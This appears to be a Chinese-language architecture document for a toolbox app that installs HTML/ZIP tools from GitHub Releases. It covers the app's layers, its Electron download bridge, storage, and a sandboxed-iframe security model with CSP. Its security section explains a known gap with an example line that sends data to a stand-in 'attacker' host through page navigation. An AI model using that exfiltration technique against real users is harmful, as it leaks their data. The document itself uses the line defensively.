# 架构说明

## 1. 目标与约束

- **默认零工具**：应用不打包任何可运行工具，也不在初始化时自动安装示例；
- **Release 驱动**：工具目录、下载与更新从配置的 GitHub 仓库 Releases 获取；
- **格式统一**：ZIP 包与单文件 HTML 都遵循同一份元数据规范；
- **桌面优先，Web 可复用，移动端可适配**：核心规则不依赖 DOM/Node，工具运行面适合 WebView 容器；
- **本地优先**：已安装工具、目录缓存与设置只保存在用户设备上，唯一的外部数据源是 GitHub API。

## 2. 分层

```text
Alp0's tools/
├─ apps/toolbox/               React 19 + TypeScript + Vite 界面
│  ├─ src/lib/                 配置、缓存、IndexedDB、GitHub 请求、运行文档构建
│  ├─ src/hooks/               路由、目录、已安装工具
│  ├─ src/components/          展示组件
│  └─ src/pages/               我的工具 / 发现 / 设置 / 工具运行
├─ apps/desktop/               Electron 主进程、preload 与 GitHub 资产下载 IPC
├─ packages/tool-core/         平台无关领域层（Zod + fflate，无 DOM/Node API）
│  ├─ src/manifest.ts          元数据 schema、校验与错误
│  ├─ src/release.ts           Release 标签、资源名、目录解析
│  ├─ src/artifact.ts          ZIP/HTML 解析、构建自检、运行文件规范化
│  ├─ src/html-manifest.ts     HTML 内嵌元数据读写
│  └─ schema/tool.schema.json  由 schema 生成的 JSON Schema
├─ scripts/                    校验/构建/发布 CLI
├─ templates/                  可复制的工具源模板
├─ tools/                      待发布工具源（初始为空）
├─ docs/                       规范与流程文档
└─ .github/workflows/          CI 与手动发布
```

界面状态与平台行为集中在 `apps/toolbox`，目录协议、版本比较、校验与打包逻辑集中在
`@alp0/tool-core`。未来 Android/HarmonyOS 端可以原样复用后者，只需替换存储、网络与 UI 适配器。

## 3. 数据流

### 3.1 同步目录

```mermaid
sequenceDiagram
  participant UI as React UI
  participant Hook as useCatalog
  participant GH as GitHub Releases API
  participant Cache as localStorage

  UI->>Hook: 应用启动 / 点击同步
  Hook->>GH: GET /repos/{owner}/{repo}/releases?per_page=100&page=N
  GH-->>Hook: Release 列表
  Hook->>Hook: parseToolRelease()
  Note over Hook: 标签、隐藏 manifest 标记、资源名<br/>任一不符合规范则忽略
  Hook->>Hook: selectLatestReleases()<br/>每个 id 取最新稳定 SemVer
  Hook->>Cache: 写入带版本号的目录缓存
  Hook-->>UI: entries / loading / error / skipped
```

- ZIP/HTML 资产下载地址来自 Release 的 `browser_download_url`；桌面端由 Electron 主进程下载（见 3.5）；
- 未配置 Token 时受 GitHub API 60 次/小时限制，缓存用于离线/失败时回退；
- 预发布与不规范的 Release 不会进入默认目录，后者会以“已忽略 N 个”提示。

### 3.2 安装和更新

```mermaid
flowchart LR
  A[选择 Release] --> B[下载 artifact]
  B --> C[inspectToolArtifact]
  C --> D{metadata 与目录一致?}
  D -- 否 --> X[报错，不落盘]
  D -- 是 --> E[prepareRuntimeFiles]
  E --> F[(IndexedDB tools / files)]
  F --> G[刷新“我的工具”]
```

更新只是同一 `id` 的版本替换：保留 `installedAt`，替换 manifest 与文件。

### 3.3 本地导入

```mermaid
flowchart LR
  A[ZIP / HTML 文件] --> B[inspectToolArtifact]
  B --> C{有合法元数据?}
  C -- 是 --> D[预填元数据表单]
  C -- 否 --> E[生成草稿 + 提示补全]
  D --> F[validateImportForm]
  E --> F
  F --> G[prepareRuntimeFiles]
  G --> H[(IndexedDB)]
```

导入不会绕过规范：即使文件缺少元数据，也通过表单生成一份符合 v1 的 manifest 后才保存。

### 3.4 运行工具

```mermaid
flowchart TD
  A[IndexedDB files] --> B[buildRuntimeDocument]
  B --> C[内联 CSS/JS/图片/CSS url/@import<br/>注入运行时 bridge]
  C --> D[无 network 权限? 是 -> 注入 CSP meta]
  D --> E[Blob URL 写入 sandboxed iframe]
  E --> F[工具 fetch 本地文件]
  F --> G[postMessage 请求]
  G --> H[父页面只响应本 iframe、本工具的 files]
  H --> F
```

为什么不是“Service Worker 提供 HTTP 风格工具 URL”：

- 在 Chromium 中，带 `sandbox` 属性的 iframe 导航会绕过同源 Service Worker；
- 若给 iframe 加 `allow-same-origin` 以便被 Service Worker 接管，工具就能访问工具箱的本地数据，违反隔离目标。

当前方案把工具在打开时转换为一个自包含文档，用 Blob URL 放进 iframe。这样：

- 不依赖 Service Worker，不要求 HTTPS 工具主机；
- iframe 可以使用纯 sandbox（不加 `allow-same-origin`），工具获得 opaque origin；
- ZIP 中的多文件资源通过静态内联 + 受限本地 fetch bridge 工作；
- 相对模块 import、XHR、动态脚本加载等不被支持，在规范中明确列为限制。

### 3.5 桌面下载桥

GitHub 的 Release 下载地址（`github.com/.../releases/download/...`）会重定向到
`release-assets.githubusercontent.com`，最终响应不包含浏览器可用的 CORS 头。因此普通网页无法用
`fetch` 读取 Release 资产；这与 GitHub API 本身允许跨域是两回事。

桌面端通过最小化的 Electron 边界解决：

```mermaid
sequenceDiagram
  participant R as React 渲染进程
  participant P as preload(contextBridge)
  participant M as Electron 主进程
  participant GH as GitHub Release 资产

  R->>P: window.alp0Desktop.downloadBytes(url)
  P->>M: ipcRenderer.invoke('alp0:download-release-asset', url)
  M->>M: 校验 URL 仅限 GitHub Release 下载路径
  M->>GH: net.fetch(url, { redirect: 'follow' })
  GH-->>M: 工具包字节
  M-->>P: Uint8Array
  P-->>R: Uint8Array
```

- 渲染进程保持 `contextIsolation: true`、`nodeIntegration: false`、`sandbox: true`；
- preload 只在顶层 frame 暴露 `window.alp0Desktop`，工具 iframe 不会得到该 API；
- IPC 处理函数检查 sender frame 为 `app://bundle/`，并验证 URL 属于 GitHub Releases 下载路径或
  GitHub Release asset API 路径；
- 资产读取、大小上限与错误映射在主进程完成；渲染进程仍会对下载到的包做元数据一致性校验。
- `pnpm package:desktop` 会把本地 Electron 运行时与 `apps/toolbox/dist` 组装成 `release/` 下的便携目录
  （`resources/app/web`），无需额外打包依赖；该目录不入库，macOS 打包需要后续使用专用打包器。

浏览器预览（`pnpm dev` / `pnpm preview`）没有这一桥接，所以只能本地导入与运行、浏览目录；界面会提示改用
`pnpm desktop`。这属于有意设计的降级，而不是静默失败。

## 4. 存储

### 4.1 localStorage

| 键 | 内容 |
| --- | --- |
| `alp0-toolbox:config:v1` | 仓库配置与可选只读 Token |
| `alp0-toolbox:catalog:v1:<owner/repo>` | Release 目录缓存（带 `fetchedAt` 与 `skipped`） |

都不是服务器状态；Token 不会随工具或 Release 发送。

### 4.2 IndexedDB

数据库 `alp0-toolbox`（版本 1）：

- `tools`：`{ id, manifest, source, installedAt, updatedAt }`；
- `files`：`{ id, files: Record<path, Uint8Array> }`。

`source` 区分 `release`（保存 repository / releaseTag / releaseUrl）与 `import`（保存原始文件名）。
两个 store 在一个事务里更新，删除/清空同样覆盖两者。

## 5. 运行安全模型

- iframe 固定带 `sandbox="allow-scripts allow-forms allow-modals"`，`downloads` 权限会追加
  `allow-downloads`；从来没有 `allow-same-origin`、`allow-top-navigation` 或 `allow-popups`；
- 工具文档的 origin 是 opaque，不能读取父页面 DOM、cookie、localStorage 或工具箱 IndexedDB；
- 未声明 `network` 时，文档 `<head>` 最前面注入 CSP：默认拒绝一切、脚本/样式仅允许 inline/data/blob、
  资源仅允许 data/blob、`connect-src 'none'`、`form-action 'none'`；
- 工具自带的 CSP 与 `<base>` 会被移除，无网络权限时 meta refresh 也会被移除；
- 本地 fetch bridge 校验 `event.source`，且只查询**当前工具**的文件表，不能跨工具读取；
- bridge 只支持 GET/HEAD；不支持 XHR。

安全边界与已知限制：

- “无网络权限”阻止脚本网络 API 与远程资源，但无法可移植地禁止页面导航；恶意工具仍可能用
  `location.href = "https://attacker/?data=..."` 把数据带到外部。因此发布仓库应只收录可信工具，
  导入未知 HTML/ZIP 前请自行审计；
- 工具页面没有 same-origin，所以依赖 localStorage/IndexedDB 的工具需要改为内存状态或等待未来的宿主存储桥；
- 工具代码里有 `eval` 等能力（CSP 允许），这是运行任意工具所必需的能力；不要把工具箱当作不可信代码的通用执行环境。

## 6. 目录与状态管理

- 路由：`#/installed`、`#/discover`、`#/settings`、`#/tool/<id>`；不引入路由库；
- 目录：`useCatalog(repository, token)` 负责缓存优先加载、自动刷新（10 分钟）、手动刷新和清除缓存；
- 已安装：`useInstalled()` 读取 IndexedDB，所有写操作完成后刷新列表；
- 全局操作状态：按工具 `id` 追踪 `install / remove / import` 忙碌状态，避免并发覆盖；
- Toast：成功/失败/信息三态，错误停留更久。
- 平台桥：`src/lib/platform.ts` 在检测到 `window.alp0Desktop` 时走 Electron IPC，否则回退到浏览器 `fetch`；
  浏览器回退会在错误信息里说明 CORS 限制，`DiscoverPage` 也会显示预览模式提示。

## 7. 测试和构建

- 核心包：Vitest，覆盖 schema、SemVer、Base64、HTML 元数据、Release 解析、ZIP/HTML 产物与路径安全；
- 应用：Vitest + happy-dom，覆盖导入表单规则、运行文档构建器、格式化/搜索/路由辅助函数；
- 根命令：
  - `pnpm typecheck`：所有工作区包 + 脚本；
  - `pnpm test`：核心包 + 应用单测；
  - `pnpm build`：生产构建；
  - `pnpm validate:tools`：没有工具时成功并提示为空。
- 开发时浏览器端验证（Edge Chromium + Playwright）覆盖：导入 ZIP/HTML、缺少元数据补全、本地 fetch bridge、
  iframe 隔离与 CSP、Release 安装/更新（目录 API 与资产均使用路由模拟）；
- Electron 桌面端使用真实公开 GitHub Release 资产验证主进程下载桥，并验证窗口、自定义协议与 preload 边界；
  端到端脚本不随默认测试命令发布。

## 8. 移动端计划（Android / HarmonyOS）

当前架构已经为移动端预留三条边界：

1. **`@alp0/tool-core`**：纯 TypeScript 领域包，包含规范、版本、打包与 Release 协议；
   可通过 JS runtime/桥接复用，或在 ArkTS/Kotlin 侧按同一 JSON Schema 与规则重写。
2. **工具格式不变**：ZIP/HTML 工具在移动端运行于 WebView/Web 组件，不需要为每个工具单独移植 UI。
3. **平台适配器**：网页端的 localStorage/IndexedDB/GitHub fetch/Blob iframe 由移动端替换为
   文件系统或数据库、平台 HTTP、原生 WebView 容器。

建议演进：

- 短期：用 Android WebView / HarmonyOS `Web` 组件嵌入当前工具箱页面，用原生外壳补上文件选择、存储和更新；
- 中期：把工具运行文档构建器（`runtime-document.ts`）与 bridge 协议抽成 `@alp0/tool-runtime`，
  不依赖 React，网页和 WebView 共用；
- 长期：原生 UI（React Native/ArkUI）只复用 `@alp0/tool-core` 与工具运行器；平台特有能力（通知、剪贴板、
  文件系统、后台更新）做成显式权限与宿主 API，而不是放进工具页面。

移动端的额外注意点：

- 移动浏览器/WebView 对 sandbox、Blob URL、下载、剪贴板和文件选择行为存在差异，需要在目标 WebView 上做矩阵测试；
- 目录缓存和已安装工具应迁移到原生存储，避免 WebView 数据被清理导致安装丢失；
- 系统级网络权限可以在宿主层加强工具级“无网络”承诺，弥补网页 CSP 无法禁止页面导航的缺口；
- 移动端原生网络栈同样不受浏览器 CORS 限制，可直接从 Releases 下载资产，不需要复刻桌面 IPC；
- 发布协议与 `minToolboxVersion` 可直接沿用，移动端只需实现自己的目录读取器。
